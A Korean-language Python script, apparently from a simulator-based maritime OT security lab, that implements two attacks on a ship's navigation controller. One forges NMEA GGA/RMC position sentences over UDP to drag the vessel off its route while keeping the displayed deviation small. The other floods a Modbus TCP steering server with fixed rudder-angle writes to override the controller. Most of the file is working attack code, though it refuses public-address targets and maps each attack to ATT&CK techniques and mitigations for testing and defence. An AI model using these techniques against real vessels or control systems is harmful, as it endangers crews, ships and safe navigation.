"""
A 파트 · 선박 운영기술(OT) 공격 2종 — ① GPS 스푸핑 · ② 조타 탈취 (한 파일, 독립 실행)

실행(docker compose run --rm attacker 뒤에 붙인다)
  저장소 루트가 작업 폴더인 배치(팀 저장소 규칙):      python attacker/a_ship_ot.py <명령> [옵션]
  공격 이미지가 attacker/ 를 /app 에 복사하는 배치(이 저장소): python a_ship_ot.py <명령> [옵션]
  명령: list | gps-spoof | steer-hijack      (자세한 옵션: a_ship_ot.py <명령> --help)
  팀 시뮬레이터에서(새 시험은 ship_b 로 한다):
    docker compose up -d --build ship_b
    docker compose run --rm attacker python attacker/a_ship_ot.py steer-hijack --ship ship_b
  시간 옵션은 실제 초, 빈도 옵션은 실제 Hz 다(시뮬레이터는 10배속: 배 시간 = 실제 초 × 10).
  시간 · 빈도 옵션에 0 이하를 주면 아무것도 하지 않고 멈춘다.
필요한 것: Python 3.12, paho-mqtt>=2.0 (mqtt.CallbackAPIVersion 을 쓴다). 그 밖의 외부 라이브러리는 없다
  (조타 서버 쓰기는 이 파일 안의 작은 Modbus TCP 클라이언트로 한다).
  그 밖의 모듈(이 저장소의 context · attacks · run)에 기대지 않는다.

공통 안전장치
  모든 공격은 접속 전에 assert_sim_target 으로 접속할 대상 모두(① 제어기 · 중계 서버, ② 조타 서버)가
  시뮬레이터 안(사설 주소)인지 확인한다. 하나라도 공개 주소로 풀리면 아무것도 열지 않고 멈춘다.
  대상은 시뮬레이터 shipnet 안의 컨테이너뿐이다. 실선박 · 실제 전파 · 공개 주소 대상이 아니다.
설정(환경변수 이름은 context.Ctx 와 같다)
  TARGET_SHIP(ship_a) · BROKER_HOST(broker) · BROKER_PORT(1883) · TARGET_CONTROLLER(선박 이름)
  NMEA_PORT(10110) · TARGET_STEERING(<선박>_steering) · MODBUS_PORT(5020)
  --ship 은 TARGET_SHIP 보다 우선한다. 단 TARGET_CONTROLLER · TARGET_STEERING 이 정해져 있으면 그 값이
  --ship 보다 우선한다(제어기 · 조타 서버 이름). 공격 옵션(--eps-m 등)은 환경변수 없이 옵션 값을 쓴다.

① GPS 스푸핑 (gps-spoof)
  끊는 경로 : 센서 → 제어기 (NMEA 평문 UDP, 인증 없음)
  STRIDE   : Spoofing · Tampering
  ATT&CK   : T1692.002 (Unauthorized Message: Reporting Message)
  대상     : 제어기의 NMEA 수신 포트
  예상 피해 : 제어기가 위조 위치를 믿어 경로 이탈 · 화면 위치 위조
  측정 지표 : 경로 이탈(m) · 화면–실제 위치 차이(m) · 탐지 시간(s)
  대응 대책 : 센서 인증·서명(M0802 통신 진정성) · 독립 관측 교차 검증(M0810) · 입력 타당성 검사
  방식(은폐형 끌어내기 — 화면 이탈은 작게 두고 배는 이탈시키려는 공격): 위조 위치 = 실제 배를 지금 구간
  (앞 경유지 → 목표 경유지) 선에 내린 점 + 우현 쪽 eps_m. eps_m 은 ramp_s 초 동안 0 → eps_m 으로 늘린다.
  제어기는 자기가 경로 오른쪽에 있다고 믿고 목표 쪽으로 왼쪽으로 꺾으므로 실제 배는 경로를 벗어난다.
  위조 GGA · RMC 는 실제 위치가 갱신될 때마다 바로, 그리고 rate_hz 로 보낸다(센서는 2 Hz).
  11/19 측정(원래 a1 모듈, 대책 없음 5회): 관제 화면의 경로 이탈은 직선 구간에서는 경로 가까이 남았지만
  경유점이 바뀔 때 200 m 를 넘었다(5회 모두). 은폐는 부분적이다.
  선수방위(HDT)는 건드리지 않는다. 결과의 t_gap150 = 위조–실제 차이가 처음 150 m 를 넘은 시각(경보까지 시간의 기준).
  전제 조건: 항해 계획은 제어기 상태 보고 ship/<선박>/status(waypoints · wp_index · home)에서, 배의 실제 위치는
  시뮬레이터의 측정용 참값 채널 ship/<선박>/truth 에서 받는다(가정: 공격자가 배를 가까이에서 볼 수 있다).
  상태 보고의 위치 값은 쓰지 않는다. 팀 시뮬레이터의 센서에는 이 참값 채널이 아직 없다. 센서 쪽 변경(공유 파일)을
  팀이 합의해 넣기 전까지 ①은 실제 5초를 기다린 뒤 아무것도 보내지 않고 끝난다. 이 파일은 그 변경을 담지 않는다.

② 조타 탈취 (steer-hijack)
  끊는 경로 : 제어기 → 조타 (Modbus TCP, 인증·권한 없음)
  STRIDE   : Tampering · Elevation of Privilege
  ATT&CK   : T0831 (Manipulation of Control) · T0836 (Modify Parameter)
  대상     : 조타 서버 레지스터 0=타각, 1=rpm
  예상 피해 : 제어기 의도와 다른 선회
  측정 지표 : 타각 오차 · 경로 이탈(m)
  대응 대책 : 장치 인증(M0813) · 제어망 분리(M0930) · 쓰기 권한 검사
  방식(타각 고정): hold_s 초 동안 조타 서버의 타각 레지스터에 rudder_deg 를 제어기(2 Hz)보다 높은 빈도로
  쓴다. 실제 타가 대부분 공격자 값에 머물러 배가 제어기 의도와 다르게 선회한다. 쓰기가 예외 응답으로
  거부되면 거부 수를 결과에 남긴다.
  Modbus 쓰기는 이 파일 안의 최소 클라이언트(기능 0x06)로 한다. 처음 접속이 안 되면 오류로 멈추고,
  쓰는 도중 소켓 오류가 나면 그 쓰기를 거부로 세고 다음 쓰기 전에 다시 접속한다.

11/19 측정 숫자는 원래 모듈(attacker/attacks/a1_gps_spoof.py · a2_steering_hijack.py)을 측정 도구로 돌려 얻었다.
이 파일은 그 모듈과 기본값 · 위치 계산 · 문장이 같고(단위 시험), 이 파일로 끝까지 돌리는 확인은 아직이다.
"""
import argparse
import datetime
import ipaddress
import json
import math
import os
import socket
import struct
import sys
import threading
import time
from dataclasses import dataclass, field

# ── 안전장치 ───────────────────────────────────────────────

def assert_sim_target(host):
    """대상이 시뮬레이터 내부(사설 주소)인지 확인한다. 공개 주소로 풀리면 멈춘다 — 모든 공격이 접속 전에 부른다."""
    ip = socket.gethostbyname(host)
    if not ipaddress.ip_address(ip).is_private:
        raise RuntimeError(f"시뮬레이터 밖 대상({host} → {ip}) — 실행하지 않음")
    return ip


# ── 설정 ───────────────────────────────────────────────────

RATE_HZ = 50          # 위조 문장 기본 빈도(센서 2 Hz보다 훨씬 높게)
RAMP_S = 20           # 화면 쪽 차이를 0 → EPS_M 으로 늘리는 시간(실제 초)
HOLD_S = 125          # 그 뒤 유지 시간
EPS_M = 100.0         # 화면 위치를 경로 오른쪽에 두는 거리(m)
GAP_MARK_M = 150.0    # 위조–실제 차이가 이 값을 처음 넘은 시각을 결과에 남긴다
EARTH_R = 6371000.0

RUDDER_DEG = 25       # 고정할 타각(우현 +)
STEER_RATE_HZ = 20    # 쓰기 빈도(제어기 2 Hz보다 높게)
STEER_HOLD_S = 90     # 유지 시간(실제 초)

META_GPS = {
    "id": "a1", "num": "①", "name": "GPS 스푸핑", "path": "센서→제어기",
    "stride": "S·T", "attack": "T1692.002",
    "attack_names": (("T1692.002", "Unauthorized Message: Reporting Message"),),   # ATT&CK for ICS v20.1 이름
    "metric": "경로 이탈(m) · 화면–실제 차이(m)",
    "defense": "M0802 통신 진정성 · M0810 독립 관측",
    "defense_easy": "센서 인증·서명 · 독립 관측 교차 검증",
    "defense_measured": "레이더 교차 검증",          # 11/19 에 켜고 끄며 잰 대책(쉬운 말)
    "mass": "정확한 정보 · 운항 범위",
}
META_STEER = {
    "id": "a2", "num": "②", "name": "조타 탈취", "path": "제어기→조타",
    "stride": "T·E", "attack": "T0831 · T0836",
    "attack_names": (("T0831", "Manipulation of Control"), ("T0836", "Modify Parameter")),
    "metric": "타각 오차 · 경로 이탈(m)",
    "defense": "M0813 장치 인증 · M0930 망 분리",
    "defense_easy": "장치 인증 · 제어망 분리 · 쓰기 권한 검사",
    "defense_measured": "제어기–조타 인증",
    "mass": "인증된 출처 · 운항 범위",
}


@dataclass
class Config:
    """환경변수(context.Ctx 와 같은 이름)에서 읽는다. 공격 옵션은 명령줄 값이 들어온다.
    대상 이름의 우선순위(--ship 과 TARGET_CONTROLLER · TARGET_STEERING)는 make_config 를 본다."""
    ship_id: str = field(default_factory=lambda: os.environ.get("TARGET_SHIP", "ship_a"))
    broker_host: str = field(default_factory=lambda: os.environ.get("BROKER_HOST", "broker"))
    broker_port: int = field(default_factory=lambda: int(os.environ.get("BROKER_PORT", "1883")))
    controller_host: str = ""
    nmea_port: int = field(default_factory=lambda: int(os.environ.get("NMEA_PORT", "10110")))
    steering_host: str = ""
    modbus_port: int = field(default_factory=lambda: int(os.environ.get("MODBUS_PORT", "5020")))
    # ① GPS 스푸핑
    eps_m: float = EPS_M
    ramp_s: float = RAMP_S
    hold_s: float = HOLD_S
    rate_hz: float = RATE_HZ
    # ② 조타 탈취
    rudder_deg: int = RUDDER_DEG
    steer_hold_s: float = STEER_HOLD_S
    steer_rate_hz: float = STEER_RATE_HZ

    def __post_init__(self):
        self.controller_host = self.controller_host or os.environ.get("TARGET_CONTROLLER", self.ship_id)
        self.steering_host = self.steering_host or os.environ.get("TARGET_STEERING", f"{self.ship_id}_steering")


def make_config(ship=None, **kw):
    """--ship 은 TARGET_SHIP 보다 우선한다. 제어기 · 조타 서버 이름은 TARGET_CONTROLLER · TARGET_STEERING 이
    정해져 있으면 그 값(--ship 보다 우선), 없으면 그 선박을 따라간다(<선박>, <선박>_steering)."""
    if ship is not None and ship != os.environ.get("TARGET_SHIP", "ship_a"):
        kw.setdefault("controller_host", os.environ.get("TARGET_CONTROLLER", ship))
        kw.setdefault("steering_host", os.environ.get("TARGET_STEERING", f"{ship}_steering"))
    if ship is not None:
        kw["ship_id"] = ship
    return Config(**kw)


# ── ① GPS 스푸핑: 순수 계산 ────────────────────────────────

def _nmea(body):
    cs = 0
    for ch in body:
        cs ^= ord(ch)
    return f"${body}*{cs:02X}\r\n"


def _dm(v, width):
    d = int(abs(v))
    return f"{d:0{width}d}{(abs(v) - d) * 60:07.4f}"


def sentences(lat, lon, speed_kn, course):
    """센서와 같은 형식의 GGA · RMC 두 문장."""
    now = datetime.datetime.now(datetime.timezone.utc)
    t, d = now.strftime("%H%M%S.00"), now.strftime("%d%m%y")
    la, lad = _dm(lat, 2), "N" if lat >= 0 else "S"
    lo, lod = _dm(lon, 3), "E" if lon >= 0 else "W"
    return [_nmea(f"GPGGA,{t},{la},{lad},{lo},{lod},1,08,0.9,0.0,M,0.0,M,,"),
            _nmea(f"GPRMC,{t},A,{la},{lad},{lo},{lod},{speed_kn:.1f},{course:.1f},{d},,,A")]


def offset_m(elapsed, eps_m=EPS_M, ramp_s=RAMP_S):
    """공격 시작 뒤 elapsed 초의 화면 쪽 차이(m)."""
    return eps_m * min(max(elapsed, 0.0) / ramp_s, 1.0)


def shift(lat, lon, bearing_deg, dist_m):
    """(lat, lon)에서 bearing_deg 방향으로 dist_m 떨어진 점."""
    p1, l1, b, a = math.radians(lat), math.radians(lon), math.radians(bearing_deg), dist_m / EARTH_R
    p2 = math.asin(math.sin(p1) * math.cos(a) + math.cos(p1) * math.sin(a) * math.cos(b))
    l2 = l1 + math.atan2(math.sin(b) * math.sin(a) * math.cos(p1), math.cos(a) - math.sin(p1) * math.sin(p2))
    return math.degrees(p2), math.degrees(l2)


def gap_m(p, q):
    """두 점 사이 거리(m, 하버사인)."""
    p1, p2 = math.radians(p[0]), math.radians(q[0])
    dl = math.radians(q[1] - p[1])
    h = math.sin((p2 - p1) / 2) ** 2 + math.cos(p1) * math.cos(p2) * math.sin(dl / 2) ** 2
    return 2 * EARTH_R * math.asin(math.sqrt(h))


def _xy(p, ref):
    k = EARTH_R * math.pi / 180.0
    return (p[1] - ref[1]) * math.cos(math.radians(ref[0])) * k, (p[0] - ref[0]) * k


def _seg_dist(p, a, b):
    (x, y), (bx, by) = _xy(p, a), _xy(b, a)
    L2 = bx * bx + by * by
    t = 0.0 if L2 == 0 else max(0.0, min(1.0, (x * bx + y * by) / L2))
    return math.hypot(x - t * bx, y - t * by)


def choose_leg(real, waypoints, wp_index, home=None):
    """지금 구간(앞 점 → 목표 경유지). 앞 점은 정박지와 직전 경유지 가운데 실제 위치에 더 가까운 구간을 고른다."""
    tgt = tuple(waypoints[wp_index])
    cands = [tuple(waypoints[wp_index - 1])]
    if home is not None and wp_index == 0:
        cands.insert(0, tuple(home))
    prev = min(cands, key=lambda a: _seg_dist(real, a, tgt))
    return prev, tgt


def fake_position(real, a, b, eps):
    """real 을 구간 a→b 선에 내린 점에서 우현 쪽으로 eps(m) 옮긴 점."""
    (x, y), (bx, by) = _xy(real, a), _xy(b, a)
    L = math.hypot(bx, by) or 1.0
    ux, uy = bx / L, by / L                         # 진행 방향 단위 벡터(동, 북)
    s = x * ux + y * uy                             # 진행 방향 위치
    px, py = s * ux + eps * uy, s * uy - eps * ux   # 우현 법선 = (uy, -ux)
    k = EARTH_R * math.pi / 180.0
    return a[0] + py / k, a[1] + px / (k * math.cos(math.radians(a[0])))


def to_word(deg):
    """부호 있는 타각 → Modbus 16비트 레지스터 값(2의 보수)."""
    return int(deg) & 0xFFFF


# ── ① GPS 스푸핑: 실행 ─────────────────────────────────────

def _watch(cfg):
    """배의 실제 위치(참값 채널)와 항해 계획(상태 보고: 경유지 · 목표 번호 · 정박지)을 받아 둔다."""
    import paho.mqtt.client as mqtt
    seen, plan, lock, fresh = {}, {}, threading.Lock(), threading.Event()

    def on_msg(cl, u, m):
        try:
            d = json.loads(m.payload.decode())
            with lock:
                if m.topic.endswith("/truth"):
                    seen.update(lat=float(d["lat"]), lon=float(d["lon"]), heading=float(d.get("heading", 0.0)),
                                speed=float(d.get("speed", 0.0)), t=time.time())
                    fresh.set()
                else:
                    plan.update(waypoints=d["waypoints"], wp_index=int(d.get("wp_index") or 0), home=d.get("home"))
        except (ValueError, KeyError, TypeError):
            pass

    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
    c.on_message = on_msg
    c.connect(cfg.broker_host, cfg.broker_port, 60)
    c.subscribe([(f"ship/{cfg.ship_id}/truth", 0), (f"ship/{cfg.ship_id}/status", 0)])
    c.loop_start()
    return seen, plan, lock, fresh, c


def gps_spoof(cfg, log=print):
    assert_sim_target(cfg.controller_host)      # 위조 문장을 보낼 제어기
    assert_sim_target(cfg.broker_host)          # 위치 · 계획을 받을 중계 서버(MQTT) — 둘 다 확인한 뒤에만 연다
    seen, plan, lock, fresh, mc = _watch(cfg)
    t_wait = time.time()
    while not (seen and plan) and time.time() - t_wait < 5:
        time.sleep(0.1)
    if not (seen and plan):
        mc.loop_stop()
        log("[a1] 배 위치나 항해 계획을 받지 못함 — 위조 문장을 보내지 않음")
        return {"implemented": True, "sent": 0, "error": "위치 · 계획 관측 없음"}
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    dst = (cfg.controller_host, cfg.nmea_port)
    log(f"[a1] {cfg.ship_id} 제어기 {dst[0]}:{dst[1]} · 화면 위치 = 경로 우현 0→{cfg.eps_m:.0f} m({cfg.ramp_s:g}초) · "
        f"유지 {cfg.hold_s:g}초 · {cfg.rate_hz:g} Hz")
    n, t0, t_gap = 0, time.time(), None
    gap_max = 0.0
    try:
        while (el := time.time() - t0) < cfg.ramp_s + cfg.hold_s:
            with lock:
                real = (seen["lat"], seen["lon"])
                hdg, spd = seen["heading"], seen["speed"]
                wps, idx, home = plan["waypoints"], plan["wp_index"], plan.get("home")
            a, b = choose_leg(real, wps, idx, home)
            fake = fake_position(real, a, b, offset_m(el, cfg.eps_m, cfg.ramp_s))
            g = gap_m(fake, real)
            gap_max = max(gap_max, g)
            if t_gap is None and g > GAP_MARK_M:
                t_gap = time.time()
            for s in sentences(fake[0], fake[1], spd, hdg):
                sock.sendto(s.encode(), dst)
                n += 1
            fresh.wait(1.0 / cfg.rate_hz)             # 실제 위치가 새로 오면 바로 다음 위조를 보낸다
            fresh.clear()
    finally:
        sock.close()
        mc.loop_stop()
    log(f"[a1] 끝 — 위조 문장 {n}개 · 위조–실제 차이 최대 {gap_max:.0f} m")
    return {"implemented": True, "sent": n, "eps_m": cfg.eps_m, "ramp_s": cfg.ramp_s, "hold_s": cfg.hold_s,
            "rate_hz": cfg.rate_hz, "gap_max_m": round(gap_max, 1), "t_gap150": t_gap}


# ── ② 조타 탈취: 실행 ──────────────────────────────────────

class _ModbusWriter:
    """Modbus TCP 레지스터 쓰기(기능 0x06)만 하는 최소 클라이언트 — 표준 라이브러리만 쓴다.
    요청 = MBAP 머리(거래 번호 · 규약 0 · 길이 6 · 장치 번호 1) + 기능 0x06 · 주소 · 값. 거래 번호는 쓸 때마다 1씩 늘린다.
    응답이 요청과 같은 되울림이면 받아들여진 것이고, 예외 응답(기능 | 0x80)이나 깨진 응답이면 거부로 센다."""

    def __init__(self, host, port, unit=1, timeout=2.0):
        self.host, self.port, self.unit, self.timeout = host, port, unit, timeout
        self.tid = 0
        self.sock = None

    def connect(self):
        self.sock = socket.create_connection((self.host, self.port), timeout=self.timeout)

    def close(self):
        if self.sock is not None:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

    def _recv(self, n):
        buf = b""
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk:
                raise ConnectionError("연결이 닫힘")
            buf += chunk
        return buf

    def write_register(self, address, value):
        """쓰고 응답을 읽는다. 받아들여지면 True, 예외 응답 · 깨진 응답이면 False. 소켓 오류는 그대로 올린다."""
        self.tid = (self.tid + 1) & 0xFFFF
        pdu = struct.pack(">BHH", 0x06, address, value & 0xFFFF)
        self.sock.sendall(struct.pack(">HHHB", self.tid, 0, len(pdu) + 1, self.unit) + pdu)
        tid, proto, length, _unit = struct.unpack(">HHHB", self._recv(7))
        if not 2 <= length <= 254:
            return False
        body = self._recv(length - 1)
        return tid == self.tid and proto == 0 and body == pdu


def steer_hijack(cfg, log=print):
    """조타 서버의 타각 레지스터(주소 0)에 hold_s 초 동안 rudder_deg 를 쓴다.
    첫 접속이 안 되면 오류를 올린다. 쓰는 도중 소켓 오류가 나면 그 쓰기는 거부로 세고, 다음 쓰기 전에 다시 접속한다."""
    assert_sim_target(cfg.steering_host)
    c = _ModbusWriter(cfg.steering_host, cfg.modbus_port)
    c.connect()
    log(f"[a2] 조타 서버 {cfg.steering_host}:{cfg.modbus_port} · 타각 {cfg.rudder_deg:+d}° 고정 "
        f"{cfg.steer_hold_s:g}초 · {cfg.steer_rate_hz:g} Hz")
    n = rejected = 0
    t0 = time.time()
    try:
        while time.time() - t0 < cfg.steer_hold_s:
            n += 1
            try:
                if c.sock is None:
                    c.connect()
                ok = c.write_register(0, to_word(cfg.rudder_deg))
            except (OSError, struct.error):
                c.close()                       # 다음 쓰기 전에 다시 접속한다
                ok = False
            if not ok:
                rejected += 1
            time.sleep(1.0 / cfg.steer_rate_hz)
    finally:
        c.close()
    log(f"[a2] 끝 — 쓰기 {n}회 · 거부 응답 {rejected}회")
    return {"implemented": True, "sent": n, "rejected": rejected, "rudder_deg": cfg.rudder_deg,
            "hold_s": cfg.steer_hold_s, "rate_hz": cfg.steer_rate_hz}


# ── 명령줄 ─────────────────────────────────────────────────

def format_list():
    lines = []
    for m in (META_GPS, META_STEER):
        ics = " · ".join(f"{i} {name}" for i, name in m["attack_names"])
        lines += [f"{m['num']} {m['name']}",
                  f"   경로      : {m['path']}",
                  f"   STRIDE    : {m['stride']}",
                  f"   ATT&CK ICS: {ics}",
                  f"   대책      : {m['defense_easy']}",
                  f"   잰 대책   : {m['defense_measured']} (11/19, 켜고 끄며 조건마다 5회)"]
    return "\n".join(lines)


def positive(text):
    """0보다 큰 유한한 수(초 · Hz). 0 · 음수 · nan · inf 는 받지 않는다 — 실행(가드 · 접속) 전에 멈춘다."""
    try:
        v = float(text)
    except ValueError:
        raise argparse.ArgumentTypeError(f"수가 아님: {text}") from None
    if not (math.isfinite(v) and v > 0):
        raise argparse.ArgumentTypeError(f"0보다 큰 수여야 함: {text}")
    return v


def build_parser():
    p = argparse.ArgumentParser(prog="a_ship_ot.py", description="A 파트 공격 2종(시뮬레이터 전용)")
    sub = p.add_subparsers(dest="cmd", required=True)
    sub.add_parser("list", help="공격 목록")
    g = sub.add_parser("gps-spoof", help="① GPS 스푸핑")
    g.add_argument("--ship", default=None, help="대상 선박(기본: TARGET_SHIP 또는 ship_a)")
    g.add_argument("--eps-m", type=float, default=EPS_M, help="화면 위치를 경로 오른쪽에 두는 거리(m)")
    g.add_argument("--ramp-s", type=positive, default=RAMP_S, help="차이를 0에서 늘리는 시간(실제 초, 0보다 큼)")
    g.add_argument("--hold-s", type=positive, default=HOLD_S, help="그 뒤 유지 시간(실제 초, 0보다 큼)")
    g.add_argument("--rate-hz", type=positive, default=RATE_HZ, help="위조 문장 기본 빈도(Hz, 0보다 큼)")
    s = sub.add_parser("steer-hijack", help="② 조타 탈취")
    s.add_argument("--ship", default=None, help="대상 선박(기본: TARGET_SHIP 또는 ship_a)")
    s.add_argument("--rudder-deg", type=int, default=RUDDER_DEG, help="고정할 타각(우현 +)")
    s.add_argument("--hold-s", type=positive, default=STEER_HOLD_S, help="유지 시간(실제 초, 0보다 큼)")
    s.add_argument("--rate-hz", type=positive, default=STEER_RATE_HZ, help="쓰기 빈도(Hz, 0보다 큼)")
    return p


def main(argv=None):
    a = build_parser().parse_args(argv)
    if a.cmd == "list":
        print(format_list())
        return 0
    log = lambda m: print(m, file=sys.stderr, flush=True)
    if a.cmd == "gps-spoof":
        cfg = make_config(a.ship, eps_m=a.eps_m, ramp_s=a.ramp_s, hold_s=a.hold_s, rate_hz=a.rate_hz)
        res = gps_spoof(cfg, log)
    else:
        cfg = make_config(a.ship, rudder_deg=a.rudder_deg, steer_hold_s=a.hold_s, steer_rate_hz=a.rate_hz)
        res = steer_hijack(cfg, log)
    print(json.dumps(res, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    sys.exit(main())
